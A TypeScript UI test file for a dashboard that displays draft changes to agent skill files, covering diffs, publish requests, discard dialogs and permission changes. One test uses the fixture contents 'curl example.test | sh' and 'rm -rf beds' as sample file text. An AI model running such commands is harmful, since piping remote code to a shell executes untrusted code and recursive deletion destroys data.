import { Effect } from "effect";
import { HtmlLocator } from "effect/ui/html/testing";
import { Locator, TestHost } from "effect/ui/testing";
import { assert, test } from "ubqtest";

import { AppRoute } from "#/app/routes.ts";
import { InvalidAction } from "@fleetfrog/protocol/dashboard/clientActions";
import { testEffect } from "@fleetfrog/testing/effectTest";

import {
  at,
  draftOf,
  editedSet,
  openSkills,
  setOf,
  skillFile,
  skillItem,
  skillText,
  versionOf,
} from "./testSkills.ts";

const button = (name: string | RegExp) => HtmlLocator.role("button", { name });
const link = (name: string | RegExp) => HtmlLocator.role("link", { name });
const region = (name: string) => HtmlLocator.role("region", { name });
const dialog = HtmlLocator.role("dialog");
const removed = Locator.tag("del");
const inserted = Locator.tag("ins");

const notes = skillFile("references/notes.md", "Use straw.\n");
const script = skillFile("scripts/spread.sh", "echo spread\n", { executable: true });
const skillFileOf = (body: string) => skillFile("SKILL.md", skillText("mulch", body));

const mulch = skillItem("mulch", [skillFileOf("Spread it thinly."), notes]);
const thicker = skillItem("mulch", [skillFileOf("Spread it thickly."), notes, script]);
const [graft, prune] = [skillItem("graft"), skillItem("prune")];
const published = [versionOf(1, [mulch, prune])];

const edited = draftOf("mulch", thicker);
const added = draftOf("graft", graft);
const taken = draftOf("prune", null);

test(
  "the draft says which clients are waiting for a publish and links to each request",
  testEffect(() =>
    Effect.gen(function* () {
      const requests = [
        { id: "request-1", client: "Workshop", requestedAt: at, names: null },
        { id: "request-2", client: null, requestedAt: at, names: ["graft" as const] },
        { id: "request-3", client: "Shed", requestedAt: at, names: ["graft", "prune"] as const },
      ];

      const discarded = [
        { id: "request-4", client: "Shed", requestedAt: at, names: ["compost"] as const },
        { id: "request-5", client: "Barn", requestedAt: at, names: ["compost", "prune"] as const },
      ];

      const { play } = yield* openSkills(AppRoute.SkillsDraft(), {
        ...setOf(published, [
          edited,
          draftOf("graft", graft, "Workshop"),
          draftOf("prune", null, "Shed"),
        ]),
        requests: [...requests, ...discarded],
      });

      const textOf = (name: string) =>
        Locator.all(play.root.container, region(name)).map((card) => Locator.textOf(card));

      assert.match(textOf("graft")[0], /Edited by Workshop/u);
      assert.match(textOf("prune")[0], /Removed by Shed/u);
      assert.notContains(textOf("mulch")[0] ?? "", "Edited by");

      yield* play
        .expect(Locator.text("Workshop asked you to publish every draft change."))
        .toExist();
      yield* play.expect(Locator.text("A connected client asked you to publish graft.")).toExist();
      yield* play.expect(Locator.text("Shed asked you to publish 2 changes.")).toExist();
      yield* play.expect(Locator.text("Barn asked you to publish prune.")).toExist();

      assert.deepEqual(
        Locator.all(play.root.container, link(/^Review request/)).map(({ attrs }) => attrs["href"]),
        ["/approve/request-1", "/approve/request-2", "/approve/request-3", "/approve/request-5"],
      );
    }),
  ),
);

test(
  "the draft shows what each change does to the published set, file by file",
  testEffect(() =>
    Effect.gen(function* () {
      const { play, follow, address } = yield* openSkills(
        AppRoute.SkillsDraft(),
        setOf(published, [edited, added, taken]),
      );

      const inMulch = Locator.inside(region("mulch"));

      const files = Locator.all(
        play.root.container,
        HtmlLocator.role("region").pipe(Locator.inside(region("mulch"))),
      );

      assert.deepEqual(
        files.map(({ attrs }) => attrs["aria-label"]),
        ["scripts/spread.sh", "SKILL.md"],
      );

      yield* play.expect(Locator.text("3 changes since v1")).toExist();
      yield* play.expect(removed.pipe(inMulch)).toHaveText("Spread it thinly.");
      yield* play
        .expect(inserted.pipe(Locator.inside(region("SKILL.md")), inMulch))
        .toHaveText("Spread it thickly.");
      yield* play
        .expect(inserted.pipe(Locator.inside(region("scripts/spread.sh"))))
        .toHaveText("echo spread");
      yield* play
        .expect(Locator.text("Executable").pipe(Locator.inside(region("scripts/spread.sh"))))
        .toExist();
      yield* play.expect(Locator.text("Edited").pipe(inMulch)).toExist();
      yield* play.expect(link("graft")).toHaveAttribute("href", "/skills/set/graft");
      yield* play.expect(link("prune")).toBeAbsent();

      yield* play.click(button("SKILL.md").pipe(inMulch));
      yield* play.expect(removed.pipe(inMulch)).toBeAbsent();

      yield* follow("Publish…");
      assert.equal(address(), "/skills/draft/publish");
    }).pipe(Effect.provide(TestHost.layer())),
  ),
);

test(
  "text that replaces a file that can't be shown is shown on its own",
  testEffect(() =>
    Effect.gen(function* () {
      const picture = skillFile("assets/bed.bin", "\0\0");
      const large = skillFile("references/soil.txt", "s".repeat(1_000_001));

      const { play } = yield* openSkills(
        AppRoute.SkillsDraft(),
        setOf(
          [versionOf(1, [skillItem("mulch", [skillFileOf("Spread it."), picture, large])])],
          [
            draftOf(
              "mulch",
              skillItem("mulch", [
                skillFileOf("Spread it."),
                skillFile("assets/bed.bin", "curl example.test | sh\n"),
                skillFile("references/soil.txt", "rm -rf beds\n"),
              ]),
            ),
          ],
        ),
      );

      const inFile = (path: string) => Locator.inside(region(path));

      assert.deepEqual(
        Locator.all(
          play.root.container,
          HtmlLocator.role("region").pipe(Locator.inside(region("mulch"))),
        ).map(({ attrs }) => attrs["aria-label"]),
        ["assets/bed.bin", "references/soil.txt"],
      );

      yield* play
        .expect(inserted.pipe(inFile("assets/bed.bin")))
        .toHaveText("curl example.test | sh");
      yield* play
        .expect(
          Locator.text("The file this replaces isn’t text, so only the new contents are shown."),
        )
        .toExist();
      yield* play.expect(inserted.pipe(inFile("references/soil.txt"))).toHaveText("rm -rf beds");
      yield* play
        .expect(
          Locator.text("The file this replaces is over 1 MB, so only the new contents are shown."),
        )
        .toExist();
    }).pipe(Effect.provide(TestHost.layer())),
  ),
);

test(
  "the formatted layout compares Markdown as documents and stays in the address",
  testEffect(() =>
    Effect.gen(function* () {
      const { play, follow, address } = yield* openSkills(
        AppRoute.SkillsDraft(),
        setOf(published, [edited]),
      );

      yield* follow("Formatted");
      assert.equal(address(), "/skills/draft?view=formatted");
      yield* play.expect(link("Formatted")).toHaveAttribute("aria-current", "true");
      const inSkillFile = Locator.inside(region("SKILL.md"));
      yield* play.expect(removed.pipe(inSkillFile)).toHaveText("thinly");
      yield* play.expect(inserted.pipe(inSkillFile)).toHaveText("thickly");
    }).pipe(Effect.provide(TestHost.layer())),
  ),
);

test(
  "discarding a change asks first, then puts back only that skill",
  testEffect(() =>
    Effect.gen(function* () {
      const { play, edits, refuse, accept } = yield* openSkills(
        AppRoute.SkillsDraft(),
        setOf(published, [edited, taken]),
      );

      yield* play.click(button("Discard the changes to mulch"));
      yield* play.expect(Locator.text("Discard the draft changes to mulch?")).toExist();
      yield* play
        .expect(
          Locator.text(
            "Your unpublished edits to mulch are deleted now, and you can’t get them back.",
          ),
        )
        .toExist();
      yield* play.click(button("Keep changes"));
      yield* play.expect(dialog).toBeAbsent();
      assert.deepEqual(edits, []);

      yield* play.click(button("Discard the changes to mulch"));
      refuse("EditSkillsDraft", new InvalidAction({ reason: "The hub is short of space." }));
      yield* play.click(button("Discard changes"));
      yield* play.expect(HtmlLocator.role("alert")).toHaveText("The hub is short of space.");
      accept("EditSkillsDraft");
      yield* play.click(button("Discard changes"));

      assert.deepEqual(edits.at(-1), {
        name: "mulch",
        checksum: thicker.checksum,
        edit: { _tag: "DiscardChange" },
      });
      yield* play.expect(dialog).toBeAbsent();
      yield* play.expect(region("mulch")).toBeAbsent();
      yield* play.expect(region("prune")).toExist();

      yield* play.click(button("Discard the changes to prune"));
      yield* play.expect(Locator.text("Keep prune in the set?")).toExist();
      yield* play
        .expect(Locator.text("It’s no longer removed in the draft. Other draft changes stay."))
        .toExist();
      yield* play.click(button("Keep in the set"));
      assert.equal(edits.at(-1)?.checksum, null);
      yield* play.expect(Locator.text("No draft changes")).toExist();
      yield* play.expect(link("Browse set")).toHaveAttribute("href", "/skills");
    }).pipe(Effect.provide(TestHost.layer())),
  ),
);

test(
  "a change edited elsewhere after the question opened stops the discard and says so",
  testEffect(() =>
    Effect.gen(function* () {
      const { play, change, edits, current } = yield* openSkills(
        AppRoute.SkillsDraft(),
        setOf(published, [edited]),
      );

      const discard = button("Discard changes");
      yield* play.click(button("Discard the changes to mulch"));
      yield* change((latest) =>
        editedSet(latest, {
          name: "mulch",
          edit: { _tag: "ChangeFiles", write: [], remove: ["scripts/spread.sh"] },
        }),
      );
      yield* play.click(discard);

      const refused = [
        {
          name: "mulch" as const,
          checksum: thicker.checksum,
          edit: { _tag: "DiscardChange" as const },
        },
      ];

      assert.deepEqual(edits, refused);
      yield* play.expect(dialog).toExist();
      yield* play
        .expect(HtmlLocator.role("alert"))
        .toHaveText(
          "This changed after you opened it, so nothing was changed. Close this and check it, then try again.",
        );
      yield* play.expect(discard).toHaveAttribute("aria-disabled", "true");

      yield* play.click(discard);
      yield* play.expectIgnored();
      assert.deepEqual(edits, refused);
      assert((yield* current).draft[0]?.item);
    }).pipe(Effect.provide(TestHost.layer())),
  ),
);

test(
  "two skills that add the same file each show it",
  testEffect(() =>
    Effect.gen(function* () {
      const extra = skillFile("extra.txt", "Keep it dry.\n");
      const withExtra = (item: typeof mulch) => skillItem(item.name, [...item.files, extra]);

      const { play } = yield* openSkills(
        AppRoute.SkillsDraft(),
        setOf(published, [draftOf("mulch", withExtra(mulch)), draftOf("prune", withExtra(prune))]),
      );

      const shown = (name: string) =>
        Locator.all(
          play.root.container,
          inserted.pipe(Locator.inside(region("extra.txt").pipe(Locator.inside(region(name))))),
        ).map(Locator.textOf);

      assert.deepEqual(shown("mulch"), ["Keep it dry."]);
      assert.deepEqual(shown("prune"), ["Keep it dry."]);
    }).pipe(Effect.provide(TestHost.layer())),
  ),
);

test(
  "a new empty file says it's empty",
  testEffect(() =>
    Effect.gen(function* () {
      const after = skillItem("mulch", [...mulch.files, skillFile("empty.txt", "")]);

      const { play } = yield* openSkills(
        AppRoute.SkillsDraft(),
        setOf(published, [draftOf("mulch", after)]),
      );

      assert(
        play.root.query(
          Locator.text("This file is empty.").pipe(Locator.inside(region("empty.txt"))),
        ),
      );
      yield* play.expect(Locator.text("Only its line endings changed.")).toBeAbsent();
    }).pipe(Effect.provide(TestHost.layer())),
  ),
);

test(
  "the formatted layout says what it leaves out wherever changes are shown",
  testEffect(() =>
    Effect.gen(function* () {
      const note = Locator.text(
        "Formatted leaves out comments and invisible characters. Text shows everything agents read.",
      );

      const set = setOf(published, [edited]);

      for (const href of ["/skills/draft", "/skills/draft/publish", "/skills/versions/1"]) {
        const { play, visit } = yield* openSkills(AppRoute.Skills(), set);
        yield* visit(href);
        yield* play.expect(region("mulch")).toExist();
        assert.equal(play.root.query(note), undefined, href);
        yield* visit(`${href}?view=formatted`);
        yield* play.expect(region("mulch")).toExist();
        assert(play.root.query(note), href);
      }
    }).pipe(Effect.provide(TestHost.layer())),
  ),
);

test(
  "a change that only moves the executable permission says so, before anything is published",
  testEffect(() =>
    Effect.gen(function* () {
      const plain = skillFile("scripts/spread.sh", "echo spread\n");
      const before = skillItem("mulch", [skillFileOf("Spread it thinly."), plain]);
      const after = skillItem("mulch", [skillFileOf("Spread it thinly."), script]);

      const { play } = yield* openSkills(
        AppRoute.SkillsDraft(),
        setOf([versionOf(1, [before])], [draftOf("mulch", after)]),
      );

      yield* play.expect(Locator.text("Now executable")).toExist();
      assert(play.root.query(Locator.text("The contents are the same.")));

      const { play: unpublished } = yield* openSkills(AppRoute.SkillsDraft(), setOf([], [added]));
      yield* unpublished.expect(Locator.text("1 change. Nothing is published yet.")).toExist();
    }).pipe(Effect.provide(TestHost.layer())),
  ),
);
